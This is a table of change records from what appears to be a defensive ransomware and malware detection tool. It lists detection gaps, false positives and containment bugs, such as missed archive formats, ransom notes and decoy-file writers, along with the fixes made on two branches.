| CR-70 | gap (missed malicious), wrong behaviour | plain-text recovery demands in five languages were missed, and some readable Unicode files were marked unsupported | corrected on `fix/detection-gaps`, no text execution or translation service |
| CR-71 | gap (missed malicious) | protector removal with volume encryption and password archives that remove the originals could read as clean | command evidence on `fix/detection-gaps` |
| CR-72 | false positive, wrong behaviour | a lone local RunOnce program received the same score as a permanent startup. A broken value could hide another value or leave the scan complete | separate one-time signal on `fix/detection-gaps`, shared persistence unchanged. See the residual risk in [the threat model](THREAT_MODEL.md) |
| CR-73 | gap (missed content) | XZ and bzip2 streams, compressed tar aliases, Java and Windows ZIP packages were missed by folder selection or member inspection | bounded reads and static entry-point evidence on `fix/detection-gaps` |
| CR-74 | gap (missed content), wrong behaviour | single-volume CAB and ARJ, ACE entries and UDF disc contents could be missed | added bounded reads on `fix/detection-gaps`. ACE compression and split volumes remain explicit gaps |
| CR-75 | gap (missed content), wrong behaviour | virtual disk contents were skipped and a VHD could appear complete | bounded standalone VHD and VHDX reads on `fix/detection-gaps`. Unsupported layouts stay partial |
| CR-76 | gap (missed malicious) | a link to a program or archive hosted on a literal IP address was treated like an ordinary page in PDF and Office documents | one static link contribution on `fix/detection-gaps`, no link followed |
| CR-77 | gap (missed content), suspected false positives | late or repeated JAR launch classes were missed and ZIP contents could be missed with a stream suffix | prioritise declared launchers within existing limits on `fix/detection-gaps`. The nine JAR alarms remain because the packages give no reliable basis for a discount |
| CR-78 | wrong behaviour (L-E5) | a refused signal after exec was discarded and one failure could interrupt cleanup | bounded retries with the original identity, failure isolation and no macOS group fallback on `fix/runtime-safety` |
| CR-79 | missed warning | encrypted-looking changes silently aged out when no process could be identified | alert-only fallback for the main file watcher on `fix/runtime-safety`, no process or session response |
| CR-80 | wrong containment | a decoy response could stop neighbouring writers, readers and unrelated children | verify one writable holder per changed file with a process handle or audit token on `fix/runtime-safety` |
| CR-81 | missed warning | memory inspection failures were visible only at debug level | bounded warnings and aggregate counts on `fix/runtime-safety` |
| CR-82 | wrong behaviour (SU-2, SU-4 and CR-21 follow-up) | incomplete uploads, JSON recursion and a worker published after shutdown | close temporary files, require a complete form, report invalid JSON and serialize spare admission with shutdown on `fix/runtime-safety` |
| CR-83 | wrong behaviour (RV-S5, RV-S6) | redirects and disabled channels could count as delivered and queue writes skipped sync | reject redirects, record delivery per channel and sync before replacement on `fix/runtime-safety` |
| CR-84 | wrong behaviour (RV-S6, S-03) | a shortened registry hid decoys, conflicting records could remove files, and stale checks repeated alerts | recover known records, require agreement for removal, check observer liveness and serialize verification on `fix/runtime-safety` |
| CR-85 | wrong behaviour (L-E5, CR-80) | a reused helper number could reappear after polling and the writer check could switch files | retain each lifetime, require a nonzero version and recheck the same changed file on `fix/runtime-safety` |
| CR-86 | wrong behaviour (CR-21, CR-82) | closing the service could leave an unready spare waiting and log an obsolete retry | cancel readiness waits and bound the time spent waiting for pending refills on `fix/runtime-safety` |
| CR-120 | missed containment (CR-80) | a writer of a decoy that forked, or opened it twice, was reported and left running | check and stop every process that holds the changed decoy for writing on `fix/runtime-safety` |
| CR-121 | wrong behaviour (CR-85) | in a long scan a later helper with a used process number was neither counted nor stopped | accept it when the kernel names a tracked parent at its start on `fix/runtime-safety` |
| CR-128 | missed containment | a suspended program that another program resumed worked on without a check, and its process number was never judged again | judge it again, suspend it a second time and kill it at the third stop, unless `--resume-pid` released it, on `fix/runtime-safety` |
| CR-132 | missed alert | encryption shared by several processes stayed below the limit of each one, and nobody was told | count them together too, at twice the number of files, and raise an alert without a stop, on `fix/runtime-safety` |
